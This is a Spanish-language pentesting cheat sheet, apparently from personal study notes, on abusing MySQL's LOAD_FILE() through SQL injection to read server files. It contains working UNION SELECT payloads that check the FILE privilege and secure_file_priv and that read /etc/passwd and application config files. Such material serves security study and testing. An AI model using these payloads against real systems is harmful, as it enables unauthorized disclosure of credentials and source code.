---
tags:
  - webapp
  - sqli
  - lfi
---
## Conceptos Clave (TL;DR)

* Con privilegio `FILE`, MySQL puede leer archivos del sistema de ficheros del servidor mediante la función `LOAD_FILE()`.
* Permite exfiltrar código fuente de la aplicación, archivos de configuración con credenciales o archivos sensibles del sistema (`/etc/passwd`).
* Requisitos: el usuario de la BD debe tener el privilegio `FILE` y el parámetro `secure_file_priv` no debe restringir la ruta.
* Es un paso habitual tras la enumeración para pasar de leer la base de datos a comprometer el host.

## Herramientas Clave

* **LOAD_FILE()**: Función nativa de MySQL para leer archivos.

## Metodología Paso a Paso

### Fase 1: Verificar privilegio FILE
Comprobar que el usuario actual posee el privilegio `FILE` consultando `information_schema.user_privileges`.

### Fase 2: Comprobar secure_file_priv
Revisar el valor de `secure_file_priv`: si está vacío, se puede leer de cualquier ruta; si apunta a un directorio, solo desde ahí; si es `NULL`, la lectura/escritura de archivos está deshabilitada.

### Fase 3: Leer archivos
Usar `LOAD_FILE('ruta')` dentro de un `UNION SELECT` para volcar el contenido en la respuesta.

## Cheat Sheet de Comandos

```sql
-- 1) VERIFICAR PRIVILEGIO FILE
' UNION SELECT 1,grantee,privilege_type FROM information_schema.user_privileges WHERE privilege_type='FILE'-- -

-- 2) COMPROBAR secure_file_priv
' UNION SELECT 1,variable_name,variable_value FROM information_schema.global_variables WHERE variable_name='secure_file_priv'-- -
--   vacío ''  => cualquier ruta
--   /ruta/    => solo esa carpeta
--   NULL      => deshabilitado

-- 3) LEER ARCHIVOS
' UNION SELECT 1,LOAD_FILE('/etc/passwd'),3-- -
' UNION SELECT 1,LOAD_FILE('/var/www/html/config.php'),3-- -
' UNION SELECT 1,LOAD_FILE('C:/inetpub/wwwroot/web.config'),3-- -
```

## "Gotchas" y Troubleshooting

* **Resultado NULL**: Si `LOAD_FILE()` devuelve NULL puede ser por falta de privilegio `FILE`, por `secure_file_priv` restrictivo, por ruta inexistente o por permisos del SO sobre el archivo.
* **Código fuente PHP**: El navegador no renderiza el PHP leído; verlo en el código fuente (Ctrl+U) o en Burp para no perder las etiquetas `<?php ?>`.
* **Rutas con barras**: En Windows usar `/` o `\\` en la ruta dentro del string.
